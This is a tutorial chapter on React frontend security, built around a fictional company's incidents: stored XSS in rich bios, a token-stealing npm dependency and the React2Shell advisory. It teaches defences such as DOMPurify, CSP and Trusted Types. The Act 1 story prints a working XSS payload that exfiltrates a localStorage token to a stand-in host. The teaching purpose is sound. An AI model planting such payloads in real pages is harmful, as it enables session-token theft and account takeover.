---
title: Chapter 15 · Frontend security
track: React
date: 2026-12-01
summary: How PulseStream survived a creator bio that ran code, an npm package that stole tokens and the real React2Shell security warning of December 2025. Covers JSX escaping, DOMPurify, URL checks, CSP with nonces, Trusted Types, token storage and the BFF, CSRF and Server Actions, RSC risks and supply-chain safety.
---

Karan is on the sofa with a plate of dal-chawal. The on-call laptop is closed, and there hasn't been one alert for nine days. This chapter begins on that quiet evening. After it, you know who may run code in your page and what that code can reach. You also have a plan for the day when a serious warning arrives.

## Learning objectives

After reading this page, you'll be able to:

- Explain what JSX escaping protects and what it does not.
- Clean user HTML and check links before you use them.
- Use CSP and Trusted Types to limit what can run.
- Keep tokens away from page scripts with the BFF pattern.
- Plan what to do when a serious framework warning arrives.

## In short

By **default**, React protects you from most cross-site scripting (XSS: an attacker's code running in your page). The danger is in what you switch off or add yourself:

- `dangerouslySetInnerHTML`;
- URLs supplied by users;
- spread props (`{...obj}`);
- tokens (login keys) left in `localStorage`;
- hundreds of npm packages that run inside your page with full power.

In this chapter, PulseStream is attacked three times in one month:

- a creator bio that runs code;
- a bad dependency (a package you use) that steals tokens;
- the real **React2Shell** security warning (CVE-2025-55182, 3 December 2025).

You also get a practice plan for the next time a CVSS 10 (the worst score) warning arrives on a Wednesday morning.

## Words you need

| Word | Simple meaning |
|---|---|
| XSS | An attacker's code runs in your page |
| Origin | Scheme, host and port of a site |
| Sanitise | Remove unsafe parts from HTML |
| Escape | Show text as text, never run it as code |
| Token | A secret string that proves who you are |
| Cookie | Small data the browser sends with requests |
| CSP | Rules that say what a page may load and run |
| Nonce | A random value used only once |
| BFF | A server that serves one frontend and keeps its secrets |
| CSRF | Another site makes your browser send a request |
| Dependency | A package your code uses |
| Supply chain | All the code and tools you did not write |
| CVE | A public number for a security flaw |
| WAF | A firewall for web requests |

> **Go deeper:** the [Security and Identity track](#sec-story) goes beyond the browser. See the [BFF and token-handler pattern](#sec-oauth-flows/h-the-bff-and-token-handler-pattern-tokens-never-reach-the-browser), the [OWASP web and API risks](#sec-owasp-web-api) (a well-known list of risks), and [SBOMs and supply-chain incident response](#sec-devsecops/h-sbom-the-ingredients-label).

## The crisis

Three attacks in one month. Watch the door each time: it's never the same one.

### Act 1: the bio that ran code

**Late in year 3. A Tuesday, 20:47.**

Karan is on his sofa with a plate of dal-chawal (rice and lentils). The on-call laptop is closed beside him. There have been no alerts for nine days. In the next two hours, a few hundred characters in someone's bio will force 2,914 sessions to sign out. Rajesh will be writing an apology.

Three months earlier, Simran released a small, nice feature: **rich bios** (formatted profile text). Creators could now use bold text, italics and links to their shops. Rohan built the editor in two days. The editor made HTML, Amit's API saved the HTML, and the profile page showed it like this:

```tsx
// PulseStream Web: creator profile, the version that shipped
<div className="bio" dangerouslySetInnerHTML={{ __html: creator.bioHtml }} />
```

The pull request had one comment, from Rohan himself: "The API checks the length, so we're fine?" Nobody answered. It worked. Creators loved it.

At 20:47, an account made that afternoon saved this bio:

```html
<p>Restocks every Friday! <b>DM for early access</b></p>
<script>alert("hello")</script>
<img src="x" style="display:none"
     onerror="new Image().src='https://cdn-metrics.example/p?t='+encodeURIComponent(localStorage.getItem('ps_access_token'))">
```

**20:52.** The same account writes a comment under Priya's Drop teaser (preview post): "restock link in my bio". The teaser has 2.3 million views.

**21:04.** Raju, in Pune, opens the profile.

- The `<script>` tag does nothing. Browsers never run scripts added through `innerHTML`.
- But the image has `src="x"`, which fails to load. So its `onerror` handler runs.
- Raju's access token is sent to a server that PulseStream has never heard of.

**21:19.** The attacker's server starts *using* the stolen tokens. Each token posts the same comment, "restock link in my bio", under the newest Drop of a creator that the victim follows. Each new comment sends more viewers to the profile. It is a worm (an attack that spreads itself).

This loop made it a worm:

```mermaid
sequenceDiagram
  participant X as New attacker account
  participant API as PulseStream API
  participant V as Viewer browser
  participant S as Attacker server
  X->>API: save a bio with an img onerror payload
  X->>API: comment restock link in my bio
  loop every new viewer
    V->>API: open the profile
    API-->>V: bio HTML, rendered with dangerouslySetInnerHTML
    V->>V: the image fails to load, so onerror runs
    V->>S: the access token from localStorage
    S->>API: post the same comment with the stolen token
    Note over V,API: the comment lands under a Drop the victim follows
  end
```

**21:31.** Amit's comment API raises an alert. Comments from old accounts are up 40×, and they all have the same text.

**21:38.** Suresh alerts the web on-call person. Karan joins the call.

**21:44.** Rohan wants to help and releases a quick fix:

```ts
// The first "fix". It does nothing useful.
const cleaned = bioHtml.replace(/<script.*?<\/script>/gi, "");
```

It goes live at 21:58. The worm keeps spreading. Karan says gently: "The script tag was never the attack. It was there to distract us. The image's `onerror` attribute is the attack. There are hundreds of attributes and tags like it. You cannot clean HTML with a regex (a text pattern)."

**22:06.** Amit deletes the attacker's bio on the server and bans the account. New attacks stop, but the tokens already stolen still work.

**22:21.** Karan releases the real temporary fix: bios show as plain text, `{creator.bioText}`, until a proper fix is ready.

**22:40.** Amit cancels every session of the 1,140 accounts that posted the worm comment. He also signs out all 2,914 sessions that viewed the profile. PayFlex checkout asks for a new confirmation, so no money moved. The cost was trust, a very long night, and a statement from Rajesh the next morning.

In the war room (urgent meeting), Meera looks at the profile component. "I thought React escapes everything."

"It does," says Karan. "Unless you tell it not to. We told it not to. The prop is even called *dangerously*."

### Act 2: the dependency that read our tokens

**Nine days later. Thursday, 11:20.**

After the bio incident, Karan added a **Content Security Policy** (CSP) to both apps in **Report-Only** mode. The browser reports rule breaks but blocks nothing yet. Manoj checks the reports every morning. Today they look strange.

PulseBoard, the creator dashboard, reports `connect-src` violations (a rule about where the page may send data). Something is calling `https://telemetry-cdn.example`, a domain nobody knows. The `source-file` field in the report is not an injected script. It is PulseBoard's **own bundle**: `/assets/vendor-3f9a1c.js`.

By 11:45, Manoj finds the cause.

- A tiny colour package, five levels deep under the chart tooltip helper, released a new patch version on Monday.
- On Tuesday, Rohan ran `npm install` to add a date picker.
- That rebuilt the lockfile (the list of exact versions). A dozen indirect dependencies moved to newer versions inside their `^` ranges.
- The pull request showed 1,400 changed lines in the lockfile. Nobody read them. Nobody ever does.

The new version waited 30 seconds after loading. Then it searched `localStorage` for any key containing `token`, `auth` or `session` and sent the values out. PulseBoard kept each creator's API token in `localStorage` under `pb_token`, "so new tabs stay signed in".

**11:52.** Manoj goes back to the old lockfile and releases again. The bad code was live for about 46 hours. It affected 6,800 creators' sessions, including Priya's.

Changing payout details needs step-up multi-factor authentication (an extra identity check). Amit had added it a year earlier. So the stolen tokens could read analytics but could not move money. Mohan still had to email 6,800 creators.

"The CSP saw everything," says Manoj, "and stopped nothing. It was Report-Only."

Meera writes on the whiteboard: *Two incidents. One root cause: any JavaScript on our page can read our tokens. Ours, the attacker's, a dependency's.* She says, "I want tokens out of the browser."

### Act 3: React2Shell

**Wednesday, 3 December 2025, 08:55.** This part really happened.

Suresh reads the React team's security warning on his phone:
- **CVE-2025-55182**, CVSS **10.0**, the highest score.
- **Remote code execution with no login** (an attacker runs their own code on the server) through **Server Function endpoints**.
- It affects the React Server Components packages `react-server-dom-webpack`, `react-server-dom-parcel` and `react-server-dom-turbopack`, in React 19.0, 19.1.0–19.1.1 and 19.2.0.
- It affects **every framework that includes them**, including Next.js 15 and 16.

PulseStream Web has used Next.js for months, with Server Actions for Follow and checkout ([Chapter 12](#react-server-components)).

**09:05.** Urgent meeting: Vivek, Manoj, Suresh, Ritu and you.

"We don't even have `react-server-dom-webpack` in `package.json`," says Vivek.

"`npm ls` says it isn't installed," Manoj adds.

"Next.js includes its own copy inside the `next` package," you say. "Your framework *is* your React server. Check the Next.js warning, not only React's."

**09:40.** The list of affected apps is ready. PulseStream Web is affected. The small creator sign-up site (Next.js 15) has one test page on the App Router, so it counts as affected, too. PulseBoard, a Vite SPA with no Server Components, is not.

**09:50.** Ritu adds a temporary WAF rule at Azure Front Door. Everyone agrees it is only temporary.

**10:25.** Vivek's patched build is live on a Static Web Apps preview environment (test copy). Swati's Playwright smoke tests (quick basic tests) pass.

**11:10.** Release to production. **11:30:** checked. The build ID on the live site matches the patched build. The SBOM difference (the list of parts before and after) shows the patched Next.js release.

Then comes the part that teaches the real lesson.

- On **11 December 2025**, more warnings arrive: **CVE-2025-55184** and **CVE-2025-67779** (denial of service: stopping the service) and **CVE-2025-55183** (leaking source code). The first patched versions (19.0.1, 19.1.2, 19.2.1) closed the remote code hole. But they still had these new problems in the same code. Patch again.
- On **26 January 2026**, **CVE-2026-23864** (denial of service) arrives. Patch again.
- The safe minimum versions become **19.0.4, 19.1.5 and 19.2.4**, and later releases.

This is PulseStream's story, from the first reading to the last patch:

```mermaid
timeline
  title React2Shell at PulseStream
  section 3 December 2025
    08.55 : Suresh reads the advisory
    09.05 : War room opens
    09.40 : Inventory done, PulseStream Web and the onboarding microsite affected
    09.50 : Temporary WAF rule at Front Door
    10.25 : Patched build on a preview environment, smoke suite green
    11.10 : Production deploy
    11.30 : Verified by build ID and SBOM diff
  section Follow-ups
    11 December 2025 : Three more CVEs, patch again
    26 January 2026 : CVE-2026-23864, patch again
```

At the review meeting, Meera writes three questions:
1. Why could a creator's bio run code in a viewer's browser?
2. Why could code we never wrote read our users' tokens?
3. Why did it take 35 minutes just to find which apps had the unsafe code?

By the end of this chapter, you can answer all three.

> **Aha!** Each incident hit a different layer: **content** (stored XSS), **dependencies** (supply chain) and **the server** (an RSC security flaw). Frontend security is not one fix. It is a stack of layers. Each layer is built to expect that the one above it will fail.

## How it works in plain English

One question comes before every defence: who can run code on your page, and what can that code reach?

> [!WARNING]
> `dangerouslySetInnerHTML` can run an attacker's code. Never pass user HTML to it without cleaning it first.

### The browser threat model: who can run code on your page?

**In plain English:** everything that runs on your page can do everything your page can do. Frontend security asks two questions. What may run here? And what can it reach if something bad runs anyway?

**The everyday analogy:** your page is like a **shared flat**. Everyone with a key can open every cupboard.

- Your React code has a key.
- Every npm package in your bundle has a key.
- An analytics script from another company's server has a key.
- If an attacker adds a script, they get a key too.

Inside one **origin** (scheme + host + port, like `https://www.pulsestream.example`), all JavaScript has **exactly the same power**. Once code runs, there is no "trusted" and "untrusted" code. And in a real flat, you would notice a stranger in the kitchen. Here, nobody does.

A bad dependency runs from your own bundle file. So nothing in DevTools marks it as a stranger.

The **same-origin policy** protects you from *other* origins. A script on `evil.example` cannot read your DOM or your `localStorage`. But it does nothing about code running *inside* your origin.

```mermaid
flowchart LR
  subgraph Page["Your page: one origin, one JavaScript realm"]
    App["Your React code"]
    Deps["npm dependencies<br/>hundreds of packages"]
    Injected["Injected script<br/>via XSS"]
    Store["localStorage<br/>sessionStorage<br/>readable cookies"]
  end
  Attacker["Attacker"] -->|"stored content: bios, comments"| Injected
  Attacker -.->|"poisoned package release"| Deps
  App --> Store
  Deps --> Store
  Injected --> Store
  Store -.->|"exfiltration"| Evil["Attacker server"]
  Other["Other website"] -.->|"CSRF: forged request"| API["PulseStream API"]
  Other -.->|"clickjacking: framed page"| Page
```

What attackers want from a frontend:
- **Tokens and session cookies**, to act as the user from somewhere else.
- **Actions in the page**: post, follow, buy or change settings while the victim's tab is open.
- **Personal data** shown on screen: addresses, emails, order history.
- **Your server**, if the frontend framework also runs on a server (as with React2Shell).

How they get in:

| Door | Example at PulseStream | Main defence |
|---|---|---|
| Content other users wrote | Rich bios, comments, Drop descriptions | JSX escaping, sanitising, CSP |
| Links and URLs | `?returnTo=` parameters, creator website links | Check the protocol and origin |
| Your dependencies | The colour package | Lockfiles, review, CSP `connect-src`, keeping tokens away from JS |
| Other websites | A fake "follow" form, your checkout shown in a frame | SameSite cookies, Origin checks, `frame-ancestors` |
| The server | React2Shell | Patch fast, WAF as a temporary help, check every input |

**A real-life worked example: who could read Raju's token at 21:04?**

- PulseStream's own code: yes.
- The colour package: yes.
- The bio's `onerror` handler: yes.
- A page on `evil.example` in another tab: no, though it can make his browser *send* requests.

The three that could are not "a hacker on another site". The origin decides power, not who wrote the code.

> **Boundary check:** the same-origin policy limits **reading**, not **sending**. Another site can still make the browser send requests to you (CSRF). It can also put your page in a frame and trick clicks (clickjacking). Origin is also not the same as site. `shop.pulsestream.example` and `www.pulsestream.example` are different origins but the same site, which matters for cookies.

**Edge cases and exceptions:**

- **A forgotten subdomain.** A DNS record that still points to a deleted service can be taken by someone else. For example, the page of an old Drop is deleted, but its DNS name stays. The new owner of that address can then set cookies for the parent domain. Use `__Host-` cookies and delete DNS records together with their services.
- **Browser extensions** have more power than your page. You cannot defend against a harmful one. Keep money movement behind step-up checks, as Amit did for payouts.

### XSS in three flavours

**In plain English:** XSS is another person's code running as if it were yours. The type tells you where it hides, and so who must fix it.

**The everyday analogy:** a poisoned dish.

- **Stored** is poison in the food store: every diner gets it.
- **Reflected** is poison on an order slip that the kitchen copies onto the plate: only the person tricked into giving it gets it.
- **DOM-based** is the waiter adding it at the table, where the kitchen cannot see.

In that last case, the kitchen really has no window. The part of a URL after `#` is never sent to the server. So logs and a WAF never see it.

**Cross-site scripting (XSS)** means an attacker gets their JavaScript to run in your page, under your origin. There are three types:

| Flavour | Where the payload lives | PulseStream example |
|---|---|---|
| **Stored** | In your database, sent to every viewer | The bio worm in Act 1 |
| **Reflected** | In a URL, copied back by the server into the HTML | A search page that puts `?q=` into server HTML without escaping |
| **DOM-based** | In the URL or storage, written into the DOM by *browser* code | `element.innerHTML = location.hash.slice(1)` in a "share" widget |

"So the strange link is the worst one?" asks Rohan. "One click, and it runs."

"It gets the person who clicks," says Karan. "Stored XSS gets everyone who views the content. With our bio, that was 2,914 sessions."

Karan points at the last row. "And this is the type that React developers create most often. It lives fully in frontend code: a ref, an `innerHTML`, a widget from another company."

**A real-life worked example: who notices first?**

- The stored bio reached 2,914 sessions. Amit's comment API noticed it 44 minutes after the bio was saved.
- A reflected `?q=` attack would appear in server logs and the WAF.
- A DOM-based `#share=` attack appears only in CSP or Trusted Types reports, because the server never sees it.

> **Boundary check:** the types describe how the attack **arrives**, not the **damage**. A reflected XSS on a signed-in page can do everything a stored one can, to the people it reaches.

**Edge cases and exceptions:**

- **Mutation XSS.** A sanitiser and the browser can read the same text differently after it is turned into text again. Keep the sanitiser up to date. Never edit HTML after you have cleaned it.
- **Sleeping attacks.** Fixing the save path does not clean old database rows. Clean on render too, or clean the old rows and prove it with a query.

### What JSX escaping protects, and what it doesn't

**In plain English:** React writes your values into the page as words to show, never as instructions to follow. The exception is when you use an escape hatch (a way around the safety).

**The everyday analogy:** a person in court types exactly what a witness says. If the witness shouts "remove that from the record!", it is typed, not obeyed. `dangerouslySetInnerHTML` gives the witness the keyboard. But a URL is more than words to show. The browser *acts* on an `href` when someone clicks it.

When you write `{creator.bio}` in JSX, React does not build an HTML string. It creates a **text node** and sets its text. The browser never reads the value as HTML. So `<img onerror=...>` appears on screen as plain characters. Attribute values are the same. React sets them through DOM APIs, so a quote character cannot "break out" of an attribute.

```text
Text path (safe):
{bio}
  -> document.createTextNode(bio)
  -> shown as characters
  -> nothing executes

HTML path (dangerous):
dangerouslySetInnerHTML={{ __html: bio }}
  -> element.innerHTML = bio
  -> parsed by the HTML parser
  -> event handlers and SVG can run
```

That is why React is safe by default. The holes are where you give React something that it treats as **code or as an address**, not as text:

1. **`dangerouslySetInnerHTML`**. React passes the string straight to `innerHTML`. Everything in it is read as HTML.
2. **URLs** in `href`, `src`, `action` and `formAction`. A link to `javascript:fetch(...)` runs code when clicked. React has warned about `javascript:` URLs since 16.9, and newer versions block them in some attributes. Do not rely on that. It does not cover `data:` URLs, URLs you give to `window.location`, or URLs you pass to other libraries. Check react.dev for the exact behaviour of your version.
3. **Spreading untrusted objects as props**. `<div {...JSON.parse(widgetConfig)} />` looks harmless. But JSON can have the key `dangerouslySetInnerHTML` with an `__html` value, or an `href`. Never spread data you do not control.
4. **Going around React**: a ref plus `el.innerHTML = ...`, `eval`, `new Function`, `setTimeout` with a string, `document.write`, and Markdown libraries with raw HTML switched on.
5. **Hand-written script tags in server HTML**. You may put data in with `<script dangerouslySetInnerHTML={{ __html: JSON.stringify(data) }} />`. Then a value containing `</script>` closes your tag early and starts a new one. Frameworks escape their own data. You must escape yours: replace `<` with `\u003c`.

> **Watch out!** A `<script>` added with `innerHTML` does not run. That is why Rohan's regex seemed sensible, and why it was useless. Event attributes (`onerror`, `onload`, `onfocus` with `autofocus`), SVG elements, `<iframe srcdoc>` and many other tricks *do* run. Blocklists (lists of bad things) fail. Allow-lists (lists of allowed things), used by a real HTML parser, work.

> **Legacy vs modern:** Escaping has not changed since React's first release. Class components and `ReactDOM.render` escaped text the same way. What changed is how much can be attacked. Server rendering, Server Components and Server Functions added a server that you must protect. The npm tree of a typical app grew from dozens of packages to over a thousand.

**A real-life worked example: a viewer picks a name that looks like an image tag.**

- In a chat row, `{c.author}` makes one text node. Raju sees the plain characters.
- In an avatar's `title`, it is an attribute value: harmless.
- In an old "mentions" widget that uses a ref and `el.innerHTML`, it becomes a real `img` element, and its handler runs.

It is the same text in the same app. Only the escape hatch turned a name into a program.

> **Boundary check:** escaping depends on the **context** (where the value goes). React escapes for HTML text and attributes. It does not make a value safe inside a URL, a CSS value, an inline `script` block or a database query.

**Edge cases and exceptions:**

- **`srcDoc` on an `iframe` is HTML.** Treat it exactly like `innerHTML` and add the `sandbox` attribute (limits what the frame can do).
- **Markdown components** are usually safe by default. They become unsafe when someone turns on a raw HTML plugin "for embeds". Review the plugin list in code review.

> **Mini-challenge:** `u` comes from another user. Which of these are safe? (a) `<p>{u.name}</p>` (b) `<a href={u.website}>` (c) `<img alt={u.name} src={u.avatarUrl} />` (d) `<Card {...u.cardProps} />` (e) `<p title={u.bio}>`

<details><summary>Answer</summary>

- **(a) and (e)** are safe: text and a normal attribute value are escaped.
- **(b)** is unsafe without a protocol check (`javascript:` or `data:` links).
- **(c)** is mostly safe from scripts, because images do not run `javascript:` URLs. But it can still leak the viewer's IP and Referer (previous page address) to a tracking server. So allow only known image hosts with CSP `img-src`.
- **(d)** is unsafe: the object could carry `dangerouslySetInnerHTML`, `href` or a `style` you did not expect.

</details>

### Sanitising rich text with DOMPurify

**In plain English:** if you must show HTML that a user wrote, pass it through a filter. The filter keeps a short list of harmless tags and removes everything else.

The best rich text bug is the one you design away. In order of preference:

1. **Do not accept HTML at all.** Plain text with automatic link detection covers most "bio" needs.
2. **Save a structured format**, such as a small part of Markdown or a JSON document tree from an editor like Lexical, TipTap or ProseMirror. Turn it into React elements yourself. React then escapes everything, because you never make HTML.
3. **Accept HTML, but sanitise it** with a real sanitiser that parses HTML, and a strict **allow-list**.

**DOMPurify** is the standard sanitiser for option 3. It works like this:
1. It reads the string with the browser's own HTML parser. So it sees the same tree as the browser.
2. It visits every node. It removes any element or attribute that is not on your allow-list.
3. It checks URL attributes against a pattern of allowed protocols.
4. It turns the clean tree back into a string (or into a `TrustedHTML` object, as you will see below).

On the server there is no browser DOM. So you give DOMPurify one from **jsdom** (or use a wrapper package such as `isomorphic-dompurify` that does this for you).

**Sanitise twice: when you save and when you show.**
- **On save (server)**: the database never holds an attack, and every reader (the iOS app, emails, search results) benefits.
- **On render (browser or Server Component)**: this also covers old rows saved before the fix, rows written by another service, and future sanitiser improvements.

**The everyday analogy:** a restaurant washes vegetables when they arrive *and* again before cooking. The second wash costs little and catches what the first one missed. It also gets better with time. Sanitisers learn new tricks, and washing at render time uses them on old rows too.

The two washes, with everything that reads the saved bio:

```mermaid
flowchart LR
  ed["Creator saves a bio"] --> w["Sanitise on write<br/>server, DOMPurify allow-list"]
  w --> db[("Stored bio HTML")]
  old["Rows from before the fix<br/>or from another service"] --> db
  db --> ios["iOS app"]
  db --> mail["Emails and<br/>search snippets"]
  db --> r["Sanitise on render<br/>Server Component or SafeRichText"]
  r --> page["Profile page"]
```

> **Watch out!** Keep DOMPurify up to date. Sanitisers are in a constant race against strange browser parsing behaviour (search for "mutation XSS"). An old sanitiser version is a known hole.

**A real-life worked example: the Act 1 bio, through the shared allow-list.** Add a link with a `javascript:` `href` to see every result:

| Input piece | Output |
|---|---|
| `p` and `b` with the restock text | Kept |
| `script` and its contents | Removed, with its contents |
| `img` with `onerror` | Removed: `img` is not on the list |
| `a` with a `javascript:` `href` | Kept, but `href` removed; the extra code adds `target` and `rel` |

The creator keeps the formatting. Raju gets a bold line and a link that does nothing. Nobody gets a token.

> **Boundary check:** a sanitiser makes HTML safe for **this** browser only. Email templates and native web views (browser screens inside apps) have their own parsers. Clean HTML can also lie: a neat link to a scam shop passes every sanitiser.

**Edge cases and exceptions:**

- **Changing HTML after sanitising is unsafe.** If you cut clean HTML to 200 characters for a preview, you can cut a tag in half. Cut the text, or sanitise after cutting.
- **Check the size before parsing.** A 5 MB bio freezes the page while it is read. Limit the length first, as `SafeRichText` does.

### URLs: validate the protocol yourself

**In plain English:** a link is an instruction to the browser: "go here", or sometimes "run this". Check which one before you pass it on.

**The everyday analogy:** a hotel helper books taxis to street addresses. He refuses an envelope marked "take me wherever this says". But some URLs, like `data:`, aren't the address of a place. They carry the whole destination inside themselves.

Every URL from a user needs two checks:

- **For links**: is the **protocol** one you allow (`https:`, `http:`, `mailto:`)?
- **For redirects** (sending the user to another page): is the **destination your own origin**?

Read the URL with the `URL` constructor, not a regex. The URL parser cleans up the tricks attackers use: leading spaces, tabs and new lines inside (`java\tscript:`), mixed capital letters and backslashes. After parsing, `url.protocol` is exactly what the browser will act on.

**Open redirects** need special care (your site sends users anywhere the URL says). Your login page takes `?returnTo=/drops/42`, so users come back to where they started. Suppose it accepts `?returnTo=https://pulsestream-login.example`.

An attacker then sends phishing emails (fake messages to steal data) with a link to *your real domain*. It sends victims to *their* fake page. Only accept paths that lead to your own origin.

Watch for `//evil.example` (a URL with no protocol) and `/\evil.example` (browsers treat the backslash like a slash).

**A real-life worked example: six inputs through the two checks** in the production code below.

| Input | Result |
|---|---|
| `https://priya-shop.example` | Link allowed |
| `java` + tab + `script:...` | The parser removes the tab: `javascript:`, rejected |
| `priya-shop.example` (no scheme) | Cannot be parsed: shown as plain text |
| `/drops/42?tab=chat` as `returnTo` | Kept |
| `//evil.example` or `/\evil.example` | Goes to `/` instead |
| `https://pulsestream-verify.example` | Not a path: goes to `/` instead |

The row with no scheme shows a product bug: the editor should add `https://` while the creator types.

> **Boundary check:** a protocol check proves that a link is a web link, not that the site is honest. For example, `https://cheap-hoodies.example` passes, and the hoodie never arrives. Scam sites need reputation checks, `rel="nofollow ugc"` and a report button.

**Edge cases and exceptions:**

- **Look-alike domains.** The URL parser turns host names in other alphabets into their `xn--` form. So show `url.hostname` when you tell users where a link goes.
- **Redirects on the server** must use the same `safeRedirectPath`. The year-4 phishing war story came through a path that did not use it.

### CSP: the bouncer at the door

**In plain English:** you send a list with every page: "only these scripts, images and connections are allowed". The browser enforces it, even against code already inside the page.

A **Content Security Policy** (CSP) is a response header. It tells the browser which sources of scripts, styles, images and connections your page may use.

**The everyday analogy:** a **guard at the door with a guest list**. An attacker may get a script into the HTML, but the guard does not let it run unless it is on the list. The guard checks who comes in, not what an invited guest does inside. And a bad dependency in your own bundle *is* on the list.

The most important directives (rules):

| Directive | What it controls | PulseStream setting |
|---|---|---|
| `script-src` | Which scripts may run | Nonces plus `'strict-dynamic'` for Next.js, `'self'` for the Vite SPA |
| `connect-src` | Where `fetch`, XHR and WebSockets may connect | Own API, Application Insights data intake, Entra sign-in |
| `img-src` | Image sources | Own origin, the media CDN, `data:` |
| `frame-ancestors` | Who may put your page in an iframe | `'none'` (stops clickjacking) |
| `base-uri` | Where `<base>` may point | `'self'` |
| `form-action` | Where forms may submit | `'self'` |
| `object-src` | Plugins | `'none'` |
| `report-to` / `report-uri` | Where rule breaks are reported | The CSP report endpoint |

**Nonces.** A **nonce** is a new random value for every response.

- The server puts it in the CSP header (`script-src 'nonce-R4nd0m'`) and on every real script tag (`nonce="R4nd0m"`).
- An added script does not know this response's nonce, so it does not run.
- `'strict-dynamic'` lets scripts loaded by a trusted script run too. So split code files work without listing each one.

```mermaid
sequenceDiagram
  participant B as Browser
  participant P as proxy.ts
  participant N as Next.js render
  B->>P: GET /creators/priya
  P->>P: generate a fresh random nonce
  P->>N: forward request with CSP header carrying the nonce
  N-->>B: HTML with framework scripts tagged with the nonce, plus CSP header
  B->>B: run scripts whose nonce matches
  B->>B: block the injected script and send a report
```

**Nonces in Next.js 16.** You create the nonce in **`proxy.ts`** (the file that replaced `middleware.ts` in Next.js 16; it runs on Node.js). You set the CSP on both the request and the response. During server rendering, Next.js reads the nonce from the request's CSP header. It adds it to its own framework scripts automatically.

There is a catch, explained in the Next.js CSP guide: **nonces need dynamic rendering** (a page built for each request). A page built at build time cannot carry a new nonce for each request. So static optimisation and ISR do not apply to those pages.

The docs say Partial Prerendering does not work with a nonce-based CSP. Next.js also has **experimental** hash-based support through Subresource Integrity, which keeps static generation. Check the guide for your version before you choose.

**CSP for a Vite SPA on Static Web Apps.** PulseBoard is only static files. There is no server to make a nonce for each request. You do not need one. Vite's production build loads your code from separate files (`<script type="module" src="/assets/index-abc123.js">`). So `script-src 'self'` works, as long as you add no inline scripts. Set the header once in `staticwebapp.config.json` under `globalHeaders`. If you *must* add an inline script, allow it by its SHA-256 **hash** (a fingerprint of its text).

**`connect-src` is your fence against stealing data.** The bad package in Act 2 ran *from your own origin*, so `script-src 'self'` allowed it. What caught it was `connect-src`. The browser refused (or, in Report-Only mode, reported) the connection to an unknown host.

A tight `connect-src` changes "steal the token" into "steal the token and fail to send it anywhere".

> **Try this yourself:** Open any live site and DevTools. Go to **Network**, choose the page request and read its `content-security-policy` response header. Paste it into a CSP checker (search for "CSP Evaluator"). Most policies you find have `'unsafe-inline'` in `script-src`. That turns off most of the protection.

**Release in two steps.** First release `Content-Security-Policy-Report-Only`. Watch the reports for a week or two and fix the problems. Then switch to the header that blocks. PulseStream's mistake was not Report-Only. It was *staying* in Report-Only with nobody responsible for the switch.

**A real-life worked example: Act 2 with two headers.**

- **Report-Only:** the vendor code file loaded, its `fetch` to `telemetry-cdn.example` went out, a report was saved, and tokens leaked for about 46 hours.
- **Same policy, blocking:** the file still loads (it is `'self'`), but the `fetch` is blocked. The same report arrives, and nothing is stolen.

One word in a header name made the difference between a serious incident and a small story.

> **Boundary check:** CSP is a seat belt for when XSS already exists. It does not fix the bug. No widely supported rule limits where the whole page can go. So a script that sets `location.href` with a token in the URL is not stopped by `connect-src`.

**Edge cases and exceptions:**

- **Two policies both apply.** If the app sends a CSP and a Front Door rule adds another, the browser enforces both. Set it in one place.
- **Floods of reports.** One noisy browser extension on 100,000 browsers can send millions of reports. Limit and sample the report endpoint, and filter out extension sources.

> **Mini-challenge:** PulseBoard's CSP is blocking. A new bad package stops using `fetch`. It creates an image whose `src` is `https://telemetry-cdn.example/p?t=` plus a token. Is it blocked? What if it sets `window.location` instead?

<details><summary>Answer</summary>

The image is blocked by `img-src`, which allows only `'self'`, `data:` and the media CDN. CSP does not block the page change at all. But it is very visible: the dashboard suddenly moves to another site.

So the real fix is to have no token in JavaScript. Since the move to Static Web Apps sign-in, there is none.

</details>

### Trusted Types: type-checking the dangerous sinks

**In plain English:** the browser refuses to turn a plain string into HTML or script, unless it went through code you approved.

CSP decides *which scripts* may run. **Trusted Types** go one level deeper. They protect the **DOM sinks**: the APIs that turn strings into code or HTML, such as `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `script.src` and `eval`.

With the CSP rule `require-trusted-types-for 'script'`, those sinks **refuse plain strings**. They accept only special objects (`TrustedHTML`, `TrustedScript`, `TrustedScriptURL`). These are made by a **policy** that you registered. You name the allowed policies with the `trusted-types` rule.

**The everyday analogy:** a building where dangerous rooms open only with a key card, and only the cleaning team gives out cards. But the team must really clean. A policy that returns its input unchanged gives a card to everyone.

"I can just search our code for `innerHTML`," says Rohan. "That takes five minutes."

"And every dependency, too?" asks Karan. "With Trusted Types, you check **one policy**. A forgotten `el.innerHTML = userText` in some widget throws an error and does not run. And we get a report."

**React 19.3 added Trusted Types support.** So a `TrustedHTML` value can pass through `dangerouslySetInnerHTML` under a blocking policy. DOMPurify can return `TrustedHTML` directly with `RETURN_TRUSTED_TYPE: true`. This shows the shape only.

Check the React 19.3 release notes and DOMPurify's docs for details, and check MDN for current browser support. Browsers without Trusted Types simply ignore the rule. So treat it as an extra layer, not a replacement for sanitising.

**A real-life worked example: the share widget.** An old share widget runs `el.innerHTML = location.hash.slice(1)`.

- In Swati's staging test, Report-Only Trusted Types let it run but saved a report naming the sink and the file.
- In blocking mode, the line throws a `TypeError`: the widget breaks and nothing runs.

The report told Karan which widget to replace before the day of blocking.

> **Boundary check:** Trusted Types protect DOM **sinks**, not data. They do not check normal link URLs. They cannot fix a policy that sanitises badly. Browsers without support ignore them.

**Edge cases and exceptions:**

- **Libraries create their own policies.** Each name must be listed in `trusted-types`, or creating it throws an error. List them during Report-Only.
- **A `default` policy** catches every plain string assignment. It is fine as a temporary help while you move. It is dangerous as a permanent fix.

### Where tokens live: memory, localStorage or cookies

**In plain English:** whoever holds a token can act as the user. Where you keep it decides who else can take it.

**The everyday analogy:** hotel keys.

- `localStorage` is the key under the doormat.
- In memory is the key in your pocket while you are awake.
- An `HttpOnly` cookie is the front desk holding the key and opening your door when they see you.

The desk can't help against someone who is already in your room. An XSS can still ask it to open doors while you are there.

This is the hard truth from Act 2: **if JavaScript can read a token, every script on the page can read it.**

| Storage | Readable by injected JS? | Survives reload? | Sent automatically? | Main risk |
|---|---|---|---|---|
| `localStorage` | Yes | Yes, forever | No | Any XSS or dependency can steal it and use it for a long time |
| `sessionStorage` | Yes | Per tab | No | Same theft, shorter time window |
| In-memory variable | Harder (scripts can still intercept `fetch` while the page is open) | No | No | Lost on reload, so you need silent renewal (getting a new one quietly) |
| `HttpOnly` cookie | **No** | Yes | Yes, to its own site | CSRF, so you need SameSite and Origin checks |

